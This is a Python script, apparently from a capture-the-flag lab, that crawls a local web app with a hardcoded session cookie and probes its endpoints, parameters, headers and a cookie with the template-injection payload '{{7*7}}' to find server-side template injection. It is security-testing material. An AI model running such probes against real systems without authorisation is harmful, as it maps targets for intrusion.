import requests
from bs4 import BeautifulSoup
import re

TARGET = "http://127.0.0.1:32789"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
SSTI_PROBE = "{{7*7}}"

def get_links(url):
    """Extract all links from a page"""
    try:
        r = requests.get(url, cookies=COOKIE, timeout=10)
        soup = BeautifulSoup(r.text, 'html.parser')
        links = set()
        for a in soup.find_all('a', href=True):
            href = a['href']
            if href.startswith('/'):
                links.add(href)
            elif href.startswith(TARGET):
                links.add(href.replace(TARGET, ''))
        return links, r.text
    except Exception as e:
        print(f"[!] Error fetching {url}: {e}")
        return set(), ""

# Step 1: Crawl known pages to discover endpoints
print("[*] Step 1: Discovering endpoints...")
discovered = set()
to_visit = ['/', '/login', '/home', '/profile']
visited = set()

while to_visit:
    path = to_visit.pop(0)
    if path in visited:
        continue
    visited.add(path)
    
    url = TARGET + path
    links, body = get_links(url)
    
    # Also extract form actions
    soup = BeautifulSoup(body, 'html.parser')
    for form in soup.find_all('form', action=True):
        action = form['action']
        if action.startswith('/'):
            links.add(action)
    
    new_links = links - visited - discovered
    discovered.update(new_links)
    to_visit.extend(new_links)
    
    print(f"  Visited: {path} -> found {len(new_links)} new links")

all_endpoints = sorted(visited | discovered)
print(f"\n[*] Discovered {len(all_endpoints)} endpoints:")
for ep in all_endpoints:
    print(f"  {ep}")

# Step 2: Test each endpoint for SSTI rendering
print("\n[*] Step 2: Testing SSTI rendering on each endpoint...")

# Common parameter names to test
PARAM_NAMES = ['name', 'username', 'query', 'search', 'input', 'data', 'value', 'text', 'content', 'message', 'comment', 'title', 'subject', 'body', 'description', 'email', 'firstname', 'lastname']

for endpoint in all_endpoints:
    url = TARGET + endpoint
    
    # Test GET with query params
    for param in PARAM_NAMES[:5]:  # Test top 5 params via GET
        try:
            r = requests.get(url, params={param: SSTI_PROBE}, cookies=COOKIE, allow_redirects=False, timeout=5)
            if '49' in r.text and '{{' not in r.text:
                print(f"\n[!!!] SSTI RENDER FOUND (GET): {endpoint}?{param}={SSTI_PROBE}")
                print(f"      Response contains '49' without raw template syntax!")
                print(f"      Status: {r.status_code}, Body snippet: {r.text[:300]}")
        except:
            pass
    
    # Test POST with form params
    for param in PARAM_NAMES:
        try:
            data = {param: SSTI_PROBE}
            r = requests.post(url, data=data, cookies=COOKIE, allow_redirects=False, timeout=5)
            
            # Check direct response
            if '49' in r.text and '{{' not in r.text:
                print(f"\n[!!!] SSTI RENDER FOUND (POST direct): {endpoint} param={param}")
                print(f"      Status: {r.status_code}, Body snippet: {r.text[:300]}")
            
            # Follow redirect and check
            if r.status_code == 302:
                loc = r.headers.get('Location', '')
                if loc:
                    if not loc.startswith('http'):
                        loc = TARGET + loc
                    r2 = requests.get(loc, cookies=COOKIE, timeout=5)
                    if '49' in r2.text and '{{' not in r2.text:
                        print(f"\n[!!!] SSTI RENDER FOUND (POST->redirect): {endpoint} param={param} -> {loc}")
                        print(f"      Status: {r2.status_code}, Body snippet: {r2.text[:300]}")
        except:
            pass

# Step 3: Test Cookie/Header injection
print("\n[*] Step 3: Testing Cookie/Header SSTI...")
test_headers = {
    'X-Forwarded-For': SSTI_PROBE,
    'User-Agent': SSTI_PROBE,
    'Referer': SSTI_PROBE,
    'Accept-Language': SSTI_PROBE,
}

for header_name, header_val in test_headers.items():
    try:
        headers = {header_name: header_val}
        r = requests.get(TARGET + '/home', cookies=COOKIE, headers=headers, timeout=5)
        if '49' in r.text and '{{' not in r.text:
            print(f"\n[!!!] SSTI RENDER FOUND (Header): {header_name}")
            print(f"      Body snippet: {r.text[:300]}")
    except:
        pass

# Test cookie value injection
try:
    test_cookie = dict(COOKIE)
    test_cookie['custom'] = SSTI_PROBE
    r = requests.get(TARGET + '/home', cookies=test_cookie, timeout=5)
    if '49' in r.text and '{{' not in r.text:
        print(f"\n[!!!] SSTI RENDER FOUND (Cookie): custom={SSTI_PROBE}")
except:
    pass

print("\n[*] Done scanning.")
